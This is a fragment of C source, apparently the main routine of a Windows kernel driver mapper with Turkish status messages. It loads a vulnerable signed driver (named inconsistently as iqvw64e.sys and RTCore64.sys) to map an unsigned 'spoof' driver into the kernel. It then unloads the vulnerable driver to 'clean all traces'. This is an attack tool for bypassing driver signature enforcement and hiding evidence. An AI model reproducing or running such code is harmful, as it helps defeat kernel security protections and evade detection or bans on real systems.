    printf("  cut by lil bro\n");
    printf("============================================\n\n");

    if (argc < 2) {
        printf("Usage: mapper.exe <driver.sys>\n");
        printf("  iqvw64e.sys must be in the same folder\n");
        return 1;
    }

    /* resolve ntdll functions */
    ntdll = GetModuleHandleA("ntdll.dll");
    fnNtLoadDriver         = (pNtLoadDriver)GetProcAddress(ntdll, "NtLoadDriver");
    fnNtUnloadDriver       = (pNtUnloadDriver)GetProcAddress(ntdll, "NtUnloadDriver");
    fnRtlInitUnicodeString = (pRtlInitUnicodeString)GetProcAddress(ntdll, "RtlInitUnicodeString");
    fnRtlAdjustPrivilege   = (pRtlAdjustPrivilege)GetProcAddress(ntdll, "RtlAdjustPrivilege");

    if (!fnNtLoadDriver || !fnNtUnloadDriver || !fnRtlInitUnicodeString || !fnRtlAdjustPrivilege) {
        printf("[!] Cannot resolve ntdll functions\n");
        return 1;
    }

    /* enable SeLoadDriverPrivilege */
    if (!EnablePrivilege()) {
        printf("[!] Cannot enable driver loading privilege — run as admin\n");
        return 1;
    }
    printf("[+] SeLoadDriverPrivilege enabled\n");

    /* find kernel base */
    kernelBase = GetKernelBase();
    if (!kernelBase) {
        printf("[!] Cannot find kernel base address\n");
        return 1;
    }
    printf("[+] Kernel base: 0x%llX\n", (unsigned long long)kernelBase);

    /* build vuln driver path */
    char *lastSlash = strrchr(argv[0], '\\');
    if (lastSlash) {
        size_t dirLen = lastSlash - argv[0] + 1;
        memcpy(intelPath, argv[0], dirLen);
        intelPath[dirLen] = 0;
    } else {
        GetCurrentDirectoryA(MAX_PATH, intelPath);
        strcat_s(intelPath, MAX_PATH, "\\");
    }
    strcat_s(intelPath, MAX_PATH, VULN_DRIVER_FILE);

    /* check RTCore64 driver exists */
    if (GetFileAttributesA(intelPath) == INVALID_FILE_ATTRIBUTES) {
        printf("[!] %s bulunamadi: %s\n", VULN_DRIVER_FILE, intelPath);
        printf("[!] RTCore64.sys dosyasini mapper.exe ile ayni klasore koyun\n");
        return 1;
    }

    /* load RTCore64 driver */
    if (!LoadVulnDriver(intelPath)) {
        printf("[!] RTCore64 driver yuklenemedi\n");
        return 1;
    }

    /* map our driver */
    BOOL ok = MapDriverToKernel(argv[1], kernelBase);

    /* unload RTCore64 driver — clean all traces */
    UnloadVulnDriver();

    if (ok) {
        printf("\n[+] SPOOF DRIVER AKTIF — restart'a gerek yok\n");
        printf("[+] checker.bat ile kontrol edin\n");
    } else {
        printf("\n[!] Mapping basarisiz\n");
    }

    return ok ? 0 : 1;
}
